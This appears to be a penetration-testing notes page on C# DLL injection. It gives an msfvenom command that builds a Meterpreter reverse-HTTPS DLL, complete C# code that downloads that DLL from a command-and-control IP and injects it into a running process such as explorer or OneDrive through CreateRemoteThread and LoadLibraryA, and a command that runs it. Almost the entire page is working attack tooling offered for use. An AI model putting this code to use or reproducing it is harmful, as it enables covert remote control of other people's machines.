# C# DLL Injection

* Usually call _<mark style="color:red;">**LoadLibrary**</mark>_ Win32 API to load DLL
* But _<mark style="color:red;">**LoadLibrary**</mark>_ can NOT be invoked on a remote process
* Provide the address of _<mark style="color:red;">**LoadLibraryA**</mark>_ to _<mark style="color:red;">**CreateRemoteThread**</mark>_
* DLL must be coded in C or C# and unmanag

## To generate DLL using msfvenom

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.0.74 LPORT=443 EXITFUNC=thread -f dll -o /var/www/html/met.dll
```

```csharp
using System;
using System.Diagnostics;
using System.Net;
using System.Runtime.InteropServices;
using System.Text;

namespace dllinjection
{
    internal class Program
    {
        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, int processId);

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll")]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        // To get the address of LoadLibraryA
        [DllImport("kernel32", CharSet = CharSet.Ansi, ExactSpelling = true, SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

        // To get the address of LoadLibraryA
        [DllImport("kernel32.dll", CharSet = CharSet.Auto)]
        public static extern IntPtr GetModuleHandle(string lpModuleName);
        
        static void Main(string[] args)
        {   
            // Setup the C2 IP and the target process
            String ip = ""; 
            String procName = ""; 
            if (args.Length == 2)
            {   
                ip = args[0];
                procName = args[1];
            }   
            else
            {   
                Console.WriteLine("Please provide the C2 ip and process name to inject, e.g. .\\dllinjection.exe 192.168.0.74 explorer");
                return;
            }   

            String dir = Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments);
            
            String dllName = dir + "\\met.dll";

            // To download remote malicious DLL file
            WebClient wc = new WebClient();
            wc.DownloadFile("http://" + ip + "/met.dll", dllName);


            Process[] expProc = Process.GetProcessesByName(procName);
            int pid = expProc[0].Id;

            IntPtr hProcess = OpenProcess(0x001F0FFF, false, pid);
            IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, 0x1000, 0x3000, 0x40);
            IntPtr outSize;
            Boolean res = WriteProcessMemory(hProcess, addr, Encoding.Default.GetBytes(dllName), dllName.Length, out outSize);
            // To get the LoadLibraryA memory address
            IntPtr loadLib = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
            // Put the address to fouth argument to CreateRemoteThread
            IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, loadLib, addr, 0, IntPtr.Zero);
        }
    }
}
```

```bash
.\dllinjection.exe 192.168.0.74 OneDrive
```

<figure><img src="../.gitbook/assets/Screenshot 2024-07-13 at 10.30.38 AM.png" alt=""><figcaption></figcaption></figure>
